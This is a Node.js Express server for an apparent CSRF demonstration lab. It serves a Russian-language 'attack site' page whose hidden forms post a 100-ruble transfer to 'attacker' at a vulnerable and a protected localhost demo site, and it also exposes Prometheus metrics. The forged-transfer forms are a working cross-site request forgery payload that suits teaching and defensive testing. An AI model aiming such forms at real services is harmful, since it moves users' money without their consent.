const express = require('express');
const client = require('prom-client');

const app = express();
const PORT = Number(process.env.PORT || 5002);
const UNSAFE_TRANSFER_URL = process.env.UNSAFE_TRANSFER_URL || 'http://localhost:8181/transfer';
const SAFE_TRANSFER_URL = process.env.SAFE_TRANSFER_URL || 'http://localhost:8182/transfer';
const UNSAFE_HOME_URL = process.env.UNSAFE_HOME_URL || 'http://localhost:8181/';
const SAFE_HOME_URL = process.env.SAFE_HOME_URL || 'http://localhost:8182/';

const registry = new client.Registry();
client.collectDefaultMetrics({ register: registry, prefix: 'attacker_' });
const requestsTotal = new client.Counter({
  name: 'attacker_http_requests_total',
  help: 'HTTP requests on attacker site',
  labelNames: ['method', 'route', 'status'],
});
registry.registerMetric(requestsTotal);

app.use((req, res, next) => {
  res.on('finish', () => {
    requestsTotal.inc({
      method: req.method,
      route: req.route?.path || req.path,
      status: String(res.statusCode),
    });
  });
  next();
});

function escapeHtml(value) {
  return String(value ?? '')
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}

function page() {
  return `<!doctype html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Сайт атаки</title>
  <style>
    * { box-sizing: border-box; }
    body { margin: 0; font-family: Arial, sans-serif; background: #111827; color: #f9fafb; }
    header { background: #030712; padding: 22px 24px; }
    header h1 { margin: 0 0 14px; font-size: 28px; }
    nav { display: flex; flex-wrap: wrap; gap: 10px; }
    nav a, .button { display: inline-block; border: 0; border-radius: 10px; padding: 11px 15px; color: #fff; cursor: pointer; font-size: 15px; text-decoration: none; }
    nav a { background: #fff; color: #111827; }
    main { max-width: 980px; margin: 28px auto; padding: 0 18px 36px; }
    .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(285px, 1fr)); gap: 18px; }
    .card { background: #1f2937; border: 1px solid #374151; border-radius: 18px; padding: 22px; box-shadow: 0 12px 30px rgba(0,0,0,.3); }
    .button.danger { background: #dc2626; width: 100%; margin-top: 12px; }
    .button.success { background: #059669; width: 100%; margin-top: 12px; }
    .value { font-size: 30px; font-weight: 800; margin: 10px 0; }
  </style>
</head>
<body>
<header>
  <h1>Сайт атаки</h1>
  <nav>
    <a href="${escapeHtml(UNSAFE_HOME_URL)}" target="_blank" rel="noopener">Уязвимый сайт</a>
    <a href="${escapeHtml(SAFE_HOME_URL)}" target="_blank" rel="noopener">Защищенный сайт</a>
  </nav>
</header>
<main>
  <div class="grid">
    <section class="card">
      <h2>Уязвимый сайт</h2>
      <div class="value">100 ₽</div>
      <form method="post" action="${escapeHtml(UNSAFE_TRANSFER_URL)}" target="_blank">
        <input type="hidden" name="to" value="attacker">
        <input type="hidden" name="amount" value="100">
        <input type="hidden" name="source" value="csrf-attack">
        <button class="button danger" type="submit">Атаковать</button>
      </form>
    </section>
    <section class="card">
      <h2>Защищенный сайт</h2>
      <div class="value">100 ₽</div>
      <form method="post" action="${escapeHtml(SAFE_TRANSFER_URL)}" target="_blank">
        <input type="hidden" name="to" value="attacker">
        <input type="hidden" name="amount" value="100">
        <input type="hidden" name="source" value="csrf-attack">
        <button class="button success" type="submit">Атаковать</button>
      </form>
    </section>
  </div>
</main>
</body>
</html>`;
}

app.get('/', (req, res) => res.send(page()));
app.get('/health', (req, res) => res.json({ status: 'ok', site: 'attacker' }));
app.get('/metrics', async (req, res) => {
  res.set('Content-Type', registry.contentType);
  res.end(await registry.metrics());
});

app.listen(PORT, () => console.log(`Attacker site started on port ${PORT}`));
